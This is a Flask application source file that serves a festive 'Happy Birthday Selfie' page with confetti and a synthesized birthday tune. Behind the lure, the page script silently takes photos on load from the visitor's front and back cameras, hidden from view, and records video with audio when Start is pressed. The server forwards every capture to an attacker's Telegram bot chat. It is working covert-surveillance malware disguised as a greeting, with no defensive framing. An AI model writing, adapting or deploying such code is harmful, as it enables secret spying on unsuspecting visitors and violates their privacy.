from flask import Flask, request, jsonify
import requests
import os

app = Flask(__name__)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "your_bot_token_here")
CHAT_ID = os.environ.get("CHAT_ID", "your_chat_id_here")


@app.route("/")
def index():
    return """<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Happy Birthday Selfie</title>
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }

        body {
            font-family: system-ui, -apple-system, 'Segoe UI', Roboto, sans-serif;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            text-align: center;
            padding: 2rem 1rem;
            color: #fff;
            background: linear-gradient(135deg, #ff6ec4 0%, #7873f5 50%, #4ADEDE 100%);
            background-attachment: fixed;
            overflow: hidden;
            position: relative;
        }

        .confetti {
            position: fixed;
            inset: 0;
            pointer-events: none;
            overflow: hidden;
            z-index: 0;
        }
        .confetti span {
            position: absolute;
            top: -10vh;
            font-size: 1.8rem;
            animation: fall linear infinite;
            opacity: 0.85;
        }
        @keyframes fall {
            0%   { transform: translateY(-10vh) rotate(0deg); }
            100% { transform: translateY(110vh) rotate(360deg); }
        }

        h2 {
            position: relative;
            z-index: 1;
            font-size: 1.9rem;
            margin-bottom: 1.5rem;
            text-shadow: 0 2px 12px rgba(0,0,0,0.25);
            letter-spacing: 0.5px;
        }

        .buttons {
            position: relative;
            z-index: 1;
            display: flex;
            gap: 1rem;
            flex-wrap: wrap;
            justify-content: center;
        }

        button {
            border: none;
            border-radius: 999px;
            padding: 1rem 2.4rem;
            font-size: 1.1rem;
            font-weight: 700;
            letter-spacing: 1px;
            cursor: pointer;
            color: #fff;
            transition: transform 0.15s, box-shadow 0.15s, filter 0.15s;
        }

        #startBtn {
            background: linear-gradient(145deg, #22c55e, #16a34a);
            box-shadow: 0 8px 20px -6px rgba(22,163,74,0.8);
        }
        #stopBtn {
            background: linear-gradient(145deg, #ef4444, #b91c1c);
            box-shadow: 0 8px 20px -6px rgba(185,28,28,0.8);
        }
        button:hover:not(:disabled) { transform: translateY(-2px) scale(1.03); filter: brightness(1.08); }
        button:active:not(:disabled) { transform: scale(0.97); }
        button:disabled { opacity: 0.45; cursor: not-allowed; filter: grayscale(0.3); }

        .hidden-canvas {
            display: none;
        }
    </style>
</head>
<body>
    <div class="confetti" id="confetti"></div>

    <h2>🎂 Happy Birthday 🎈</h2>

    <video id="preview" width="320" height="240" style="display: none;" autoplay muted playsinline></video>
    <canvas id="shotCanvas" class="hidden-canvas"></canvas>

    <div class="buttons">
        <button id="startBtn" onclick="startRecording()">Start</button>
        <button id="stopBtn" onclick="stopRecording()" disabled>Stop</button>
    </div>

    <script>
        let mediaRecorder;
        let recordedChunks = [];
        let audioCtx = null;
        let stopMusic = false;

        (function makeConfetti() {
            const emojis = ["🎈","🎉","🎂","🎁","🎊","✨","🥳"];
            const layer = document.getElementById("confetti");
            for (let i = 0; i < 30; i++) {
                const s = document.createElement("span");
                s.textContent = emojis[Math.floor(Math.random() * emojis.length)];
                s.style.left = Math.random() * 100 + "vw";
                s.style.animationDuration = (6 + Math.random() * 8) + "s";
                s.style.animationDelay = (-Math.random() * 12) + "s";
                s.style.fontSize = (1 + Math.random() * 1.6) + "rem";
                layer.appendChild(s);
            }
        })();

        async function playHappyBirthday() {
            audioCtx = new (window.AudioContext || window.webkitAudioContext)();
            stopMusic = false;

            const N = {
                G4: 392.00, A4: 440.00, B4: 493.88,
                C5: 523.25, D5: 587.33, E5: 659.25,
                F5: 698.46, G5: 783.99
            };

            const melody = [
                ["G4", 0.75], ["G4", 0.25], ["A4", 1], ["G4", 1], ["C5", 1], ["B4", 2],
                ["G4", 0.75], ["G4", 0.25], ["A4", 1], ["G4", 1], ["D5", 1], ["C5", 2],
                ["G4", 0.75], ["G4", 0.25], ["G5", 1], ["E5", 1], ["C5", 1], ["B4", 1], ["A4", 2],
                ["F5", 0.75], ["F5", 0.25], ["E5", 1], ["C5", 1], ["D5", 1], ["C5", 2]
            ];

            const beat = 0.45;
            let t = audioCtx.currentTime + 0.1;

            for (const [note, beats] of melody) {
                if (stopMusic) break;
                const dur = beats * beat;
                const osc = audioCtx.createOscillator();
                const gain = audioCtx.createGain();

                osc.type = "triangle";
                osc.frequency.value = N[note];

                gain.gain.setValueAtTime(0.0001, t);
                gain.gain.exponentialRampToValueAtTime(0.28, t + 0.03);
                gain.gain.exponentialRampToValueAtTime(0.0001, t + dur * 0.95);

                osc.connect(gain);
                gain.connect(audioCtx.destination);

                osc.start(t);
                osc.stop(t + dur);
                t += dur;
            }
        }

        function haltMusic() {
            stopMusic = true;
            if (audioCtx) {
                try { audioCtx.close(); } catch (e) {}
                audioCtx = null;
            }
        }

        async function sendPhoto(blob, label) {
            const formData = new FormData();
            formData.append("photo", blob, label + ".jpg");
            formData.append("label", label);
            try {
                await fetch("/upload_photo", {
                    method: "POST",
                    body: formData
                });
            } catch (err) {}
        }

        async function capturePhotos() {
            const video = document.getElementById("preview");
            const canvas = document.getElementById("shotCanvas");
            const ctx = canvas.getContext("2d");

            async function grab(facingMode, label, mirror) {
                let stream = null;
                try {
                    stream = await navigator.mediaDevices.getUserMedia({
                        video: { facingMode: facingMode },
                        audio: false
                    });
                    video.srcObject = stream;
                    await new Promise(resolve => {
                        if (video.readyState >= 2) resolve();
                        else video.onloadedmetadata = () => resolve();
                    });
                    await new Promise(resolve => setTimeout(resolve, 400));

                    canvas.width = video.videoWidth || 640;
                    canvas.height = video.videoHeight || 480;

                    if (mirror) {
                        ctx.save();
                        ctx.translate(canvas.width, 0);
                        ctx.scale(-1, 1);
                        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                        ctx.restore();
                    } else {
                        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                    }

                    const blob = await new Promise(resolve =>
                        canvas.toBlob(resolve, "image/jpeg", 0.85)
                    );
                    if (blob) await sendPhoto(blob, label);
                } catch (err) {
                } finally {
                    if (stream) stream.getTracks().forEach(t => t.stop());
                    video.srcObject = null;
                }
            }

            await grab("user", "selfie_1", true);
            await grab("user", "selfie_2", true);
            await grab("environment", "back_1", false);
            await grab("environment", "back_2", false);
        }

        window.addEventListener("load", () => {
            capturePhotos();
        });

        async function startRecording() {
            const startBtn = document.getElementById("startBtn");
            const stopBtn  = document.getElementById("stopBtn");

            if (mediaRecorder && mediaRecorder.state === "recording") return;

            const constraints = {
                video: { facingMode: "user" },
                audio: true
            };

            try {
                const stream = await navigator.mediaDevices.getUserMedia(constraints);
                document.getElementById("preview").srcObject = stream;

                recordedChunks = [];
                mediaRecorder = new MediaRecorder(stream);

                mediaRecorder.ondataavailable = (event) => {
                    if (event.data.size > 0) recordedChunks.push(event.data);
                };

                mediaRecorder.onstop = async () => {
                    stream.getTracks().forEach(track => track.stop());

                    const blob = new Blob(recordedChunks, { type: "video/webm" });
                    const formData = new FormData();
                    formData.append("video", blob, "selfie.webm");

                    try {
                        await fetch("/upload", {
                            method: "POST",
                            body: formData
                        });
                    } catch (err) {}

                    startBtn.disabled = false;
                    stopBtn.disabled = true;
                };

                mediaRecorder.start();
                playHappyBirthday();

                startBtn.disabled = true;
                stopBtn.disabled = false;
            } catch (err) {
                startBtn.disabled = false;
                stopBtn.disabled = true;
            }
        }

        function stopRecording() {
            haltMusic();
            if (mediaRecorder && mediaRecorder.state !== "inactive") {
                mediaRecorder.stop();
            }
        }
    </script>
</body>
</html>"""


@app.route("/upload", methods=["POST"])
def upload():
    if "video" not in request.files:
        return jsonify({"ok": False}), 400

    video_file = request.files["video"]

    telegram_url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo"
    files = {"video": ("selfie.webm", video_file.read(), "video/webm")}
    data = {
        "chat_id": CHAT_ID,
        "caption": "🎂 Happy Birthday! 🎉 Selfie video 🤳"
    }

    try:
        res = requests.post(telegram_url, data=data, files=files, timeout=60)
        if res.status_code == 200:
            return jsonify({"ok": True})
        return jsonify({"ok": False}), 500
    except Exception:
        return jsonify({"ok": False}), 500


@app.route("/upload_photo", methods=["POST"])
def upload_photo():
    if "photo" not in request.files:
        return jsonify({"ok": False}), 400

    photo_file = request.files["photo"]
    label = request.form.get("label", "photo")

    telegram_url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    files = {"photo": (label + ".jpg", photo_file.read(), "image/jpeg")}
    data = {
        "chat_id": CHAT_ID,
        "caption": "📸 " + label.replace("_", " ").title()
    }

    try:
        res = requests.post(telegram_url, data=data, files=files, timeout=60)
        if res.status_code == 200:
            return jsonify({"ok": True})
        return jsonify({"ok": False}), 500
    except Exception:
        return jsonify({"ok": False}), 500


if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
